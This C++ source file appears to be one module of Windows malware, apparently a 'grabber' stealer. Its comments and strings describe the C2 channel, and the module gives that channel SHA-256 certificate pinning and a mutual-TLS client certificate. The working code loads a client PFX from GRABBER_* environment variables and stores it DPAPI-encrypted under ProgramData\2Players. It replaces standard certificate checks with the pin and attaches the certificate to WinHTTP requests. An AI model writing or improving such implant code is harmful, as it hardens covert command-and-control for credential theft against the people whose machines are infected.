// language: C++, file: tls_pin.cpp, target: Windows x64
// Pin SHA-256 (atual + proximo) e certificado de cliente para C2 mTLS.
#include "tls_pin.h"

#include <wincrypt.h>
#include <dpapi.h>

#include <cstring>
#include <vector>

namespace {

std::wstring env_wide(const wchar_t* name) {
    const DWORD need = GetEnvironmentVariableW(name, nullptr, 0);
    if (need == 0) return std::wstring();
    std::wstring value(need, L'\0');
    const DWORD got = GetEnvironmentVariableW(name, value.data(), need);
    if (got == 0) return std::wstring();
    value.resize(got);
    return value;
}

std::string wide_ascii(const std::wstring& value) {
    if (value.empty()) return std::string();
    const int need = WideCharToMultiByte(CP_ACP, 0, value.c_str(), -1, nullptr, 0,
                                         nullptr, nullptr);
    if (need <= 1) return std::string();
    std::string out(static_cast<size_t>(need - 1), '\0');
    WideCharToMultiByte(CP_ACP, 0, value.c_str(), -1, out.data(), need, nullptr, nullptr);
    return out;
}

std::string trim_ascii(std::string value) {
    while (!value.empty() && (value.back() == '\r' || value.back() == '\n' ||
                              value.back() == ' ' || value.back() == '\t')) {
        value.pop_back();
    }
    size_t start = 0;
    while (start < value.size() && (value[start] == ' ' || value[start] == '\t')) ++start;
    return value.substr(start);
}

bool pin_hex_valido(const std::string& pin) {
    if (pin.size() != 64) return false;
    for (char c : pin) {
        const bool digito = c >= '0' && c <= '9';
        const bool minuscula = c >= 'a' && c <= 'f';
        const bool maiuscula = c >= 'A' && c <= 'F';
        if (!digito && !minuscula && !maiuscula) return false;
    }
    return true;
}

std::vector<std::string> split_pins(const std::string& text) {
    std::vector<std::string> out;
    size_t start = 0;
    while (start <= text.size()) {
        size_t end = text.find_first_of("; ,\t\r\n", start);
        if (end == std::string::npos) end = text.size();
        std::string part = text.substr(start, end - start);
        if (!part.empty()) out.push_back(part);
        if (end == text.size()) break;
        start = end + 1;
    }
    return out;
}

bool decode_base64(const std::string& b64, std::vector<BYTE>* out) {
    DWORD size = 0;
    if (!CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                              CRYPT_STRING_BASE64, nullptr, &size, nullptr, nullptr)) {
        return false;
    }
    out->resize(size);
    if (size == 0) return false;
    return CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                                CRYPT_STRING_BASE64, out->data(), &size, nullptr, nullptr) != FALSE;
}

bool read_file_bytes(const std::wstring& path, std::vector<BYTE>* out) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size = {};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 || size.QuadPart > 1024 * 1024) {
        CloseHandle(file);
        return false;
    }
    out->resize(static_cast<size_t>(size.QuadPart));
    DWORD read = 0;
    const bool ok = ReadFile(file, out->data(), static_cast<DWORD>(out->size()), &read, nullptr) &&
                    read == out->size();
    CloseHandle(file);
    return ok;
}

bool write_file_bytes(const std::wstring& path, const void* data, DWORD size) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD wrote = 0;
    const bool ok = WriteFile(file, data, size, &wrote, nullptr) && wrote == size;
    CloseHandle(file);
    return ok;
}

std::wstring client_dir() {
    wchar_t programdata[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"ProgramData", programdata, MAX_PATH) == 0) {
        return std::wstring();
    }
    CreateDirectoryW((std::wstring(programdata) + L"\\2Players").c_str(), nullptr);
    return std::wstring(programdata) + L"\\2Players";
}

PCCERT_CONTEXT g_client_cert = nullptr;
HCERTSTORE g_client_store = nullptr;

PCCERT_CONTEXT find_client_cert(HCERTSTORE store) {
    PCCERT_CONTEXT cert = CertFindCertificateInStore(
        store, X509_ASN_ENCODING | PKCS_7_ASN_ENCODING, 0,
        CERT_FIND_SUBJECT_STR_W, L"2PLAYERS C2 Client", nullptr);
    if (cert) return cert;
    cert = CertEnumCertificatesInStore(store, nullptr);
    while (cert) {
        DWORD size = 0;
        if (CertGetCertificateContextProperty(cert, CERT_KEY_PROV_INFO_PROP_ID, nullptr, &size) ||
            size > 0) {
            return cert;
        }
        cert = CertEnumCertificatesInStore(store, cert);
    }
    return nullptr;
}

bool import_client_pfx(const std::vector<BYTE>& pfx, const std::wstring& password,
                       PCCERT_CONTEXT* out_cert, HCERTSTORE* out_store) {
    if (pfx.empty()) return false;
    CRYPT_DATA_BLOB blob = {};
    blob.cbData = static_cast<DWORD>(pfx.size());
    blob.pbData = const_cast<BYTE*>(pfx.data());
    HCERTSTORE store = PFXImportCertStore(&blob, password.c_str(), 0);
    if (!store) return false;
    PCCERT_CONTEXT cert = find_client_cert(store);
    if (!cert) {
        CertCloseStore(store, 0);
        return false;
    }
    *out_cert = cert;
    *out_store = store;
    return true;
}

const char kDpapiPrefix[] = "2PDPAPI1";

bool dpapi_local_protect(const std::vector<BYTE>& plain, std::vector<BYTE>& out) {
    if (plain.empty()) return false;
    DATA_BLOB in = {};
    in.pbData = const_cast<BYTE*>(plain.data());
    in.cbData = static_cast<DWORD>(plain.size());
    DATA_BLOB blob = {};
    if (!CryptProtectData(&in, L"2PLAYERS C2 client", nullptr, nullptr, nullptr,
                          CRYPTPROTECT_LOCAL_MACHINE | CRYPTPROTECT_UI_FORBIDDEN,
                          &blob) || !blob.pbData) {
        return false;
    }
    out.assign(reinterpret_cast<const BYTE*>(kDpapiPrefix),
               reinterpret_cast<const BYTE*>(kDpapiPrefix) + strlen(kDpapiPrefix));
    out.insert(out.end(), blob.pbData, blob.pbData + blob.cbData);
    LocalFree(blob.pbData);
    return true;
}

bool dpapi_local_unprotect(const std::vector<BYTE>& data, std::vector<BYTE>& out) {
    const size_t prefix = strlen(kDpapiPrefix);
    if (data.size() < prefix + 8 ||
        memcmp(data.data(), kDpapiPrefix, prefix) != 0) {
        out = data;
        return true;
    }
    DATA_BLOB in = {};
    in.pbData = const_cast<BYTE*>(data.data() + prefix);
    in.cbData = static_cast<DWORD>(data.size() - prefix);
    DATA_BLOB blob = {};
    if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr,
                            CRYPTPROTECT_UI_FORBIDDEN, &blob) || !blob.pbData) {
        return false;
    }
    out.assign(blob.pbData, blob.pbData + blob.cbData);
    LocalFree(blob.pbData);
    return true;
}

bool read_secret_file(const std::wstring& path, std::vector<BYTE>& out) {
    std::vector<BYTE> raw;
    if (!read_file_bytes(path, &raw)) return false;
    return dpapi_local_unprotect(raw, out);
}

bool write_secret_file(const std::wstring& path, const std::vector<BYTE>& plain) {
    std::vector<BYTE> protected_data;
    if (!dpapi_local_protect(plain, protected_data)) protected_data = plain;
    return write_file_bytes(path, protected_data.data(),
                            static_cast<DWORD>(protected_data.size()));
}

bool ensure_client_cert() {
    if (g_client_cert) return true;
    const std::wstring env_pfx = env_wide(L"GRABBER_CLIENT_PFX");
    const std::wstring env_pass = env_wide(L"GRABBER_CLIENT_PASS");
    if (!env_pfx.empty()) {
        const std::string b64 = wide_ascii(env_pfx);
        std::vector<BYTE> pfx;
        if (decode_base64(b64, &pfx) && import_client_pfx(pfx, env_pass, &g_client_cert, &g_client_store)) {
            return true;
        }
    }
    const std::wstring dir = client_dir();
    if (dir.empty()) return false;
    std::vector<BYTE> pfx;
    if (!read_secret_file(dir + L"\\c2-client.pfx", pfx)) return false;
    std::vector<BYTE> pass_bytes;
    std::wstring pass;
    if (read_secret_file(dir + L"\\c2-client.pass", pass_bytes)) {
        const std::string pass_ascii(pass_bytes.begin(), pass_bytes.end());
        pass.assign(pass_ascii.begin(), pass_ascii.end());
    }
    return import_client_pfx(pfx, pass, &g_client_cert, &g_client_store);
}

}  // namespace

std::string tls_pin_from_env() {
    return trim_ascii(wide_ascii(env_wide(L"GRABBER_TLS_PIN")));
}

bool tls_pin_verify(HINTERNET request, const std::string& pin_hex, std::string* erro) {
    if (pin_hex.empty()) {
        if (erro) *erro = "pin TLS ausente: conexao HTTPS recusada";
        return false;
    }
    const std::vector<std::string> pins = split_pins(pin_hex);
    if (pins.empty()) {
        if (erro) *erro = "pin TLS invalido (lista vazia)";
        return false;
    }
    for (const std::string& pin : pins) {
        if (!pin_hex_valido(pin)) {
            if (erro) *erro = "pin TLS invalido (esperado SHA-256 em 64 hex)";
            return false;
        }
    }
    PCCERT_CONTEXT cert = nullptr;
    DWORD tamanho = sizeof(cert);
    if (!WinHttpQueryOption(request, WINHTTP_OPTION_SERVER_CERT_CONTEXT, &cert, &tamanho) ||
        !cert) {
        if (erro) *erro = "sem certificado do servidor";
        return false;
    }
    BYTE hash[32] = {};
    DWORD hash_len = sizeof(hash);
    const bool ok_hash = CertGetCertificateContextProperty(cert, CERT_SHA256_HASH_PROP_ID,
                                                           hash, &hash_len) != FALSE;
    CertFreeCertificateContext(cert);
    if (!ok_hash) {
        if (erro) *erro = "sha256 do certificado falhou";
        return false;
    }
    static const char* hexdig = "0123456789abcdef";
    char hex[65] = {};
    for (int i = 0; i < 32; ++i) {
        hex[i * 2] = hexdig[hash[i] >> 4];
        hex[i * 2 + 1] = hexdig[hash[i] & 0x0F];
    }
    for (const std::string& pin : pins) {
        if (_stricmp(hex, pin.c_str()) == 0) return true;
    }
    if (erro) *erro = "pin nao confere";
    return false;
}

bool tls_apply_request(HINTERNET request, std::string* erro) {
    const std::string pins = tls_pin_from_env();
    if (!pins.empty()) {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        if (!WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
            if (erro) *erro = "falha ao configurar pin TLS";
            return false;
        }
    }
    if (ensure_client_cert()) {
        if (!WinHttpSetOption(request, WINHTTP_OPTION_CLIENT_CERT_CONTEXT,
                              (LPVOID)g_client_cert, sizeof(CERT_CONTEXT))) {
            if (erro) *erro = "falha ao configurar certificado de cliente";
            return false;
        }
    }
    return true;
}

bool tls_persist_client_from_env(std::string* erro) {
    const std::wstring env_pfx = env_wide(L"GRABBER_CLIENT_PFX");
    if (env_pfx.empty()) return true;
    const std::wstring env_pass = env_wide(L"GRABBER_CLIENT_PASS");
    const std::string b64 = wide_ascii(env_pfx);
    std::vector<BYTE> pfx;
    if (!decode_base64(b64, &pfx)) {
        if (erro) *erro = "PFX de cliente invalido";
        return false;
    }
    const std::wstring dir = client_dir();
    if (dir.empty()) {
        if (erro) *erro = "sem ProgramData";
        return false;
    }
    if (!write_secret_file(dir + L"\\c2-client.pfx", pfx)) {
        if (erro) *erro = "falha ao gravar PFX de cliente";
        return false;
    }
    const std::string pass = wide_ascii(env_pass);
    std::vector<BYTE> pass_bytes(pass.begin(), pass.end());
    write_secret_file(dir + L"\\c2-client.pass", pass_bytes);
    return true;
}
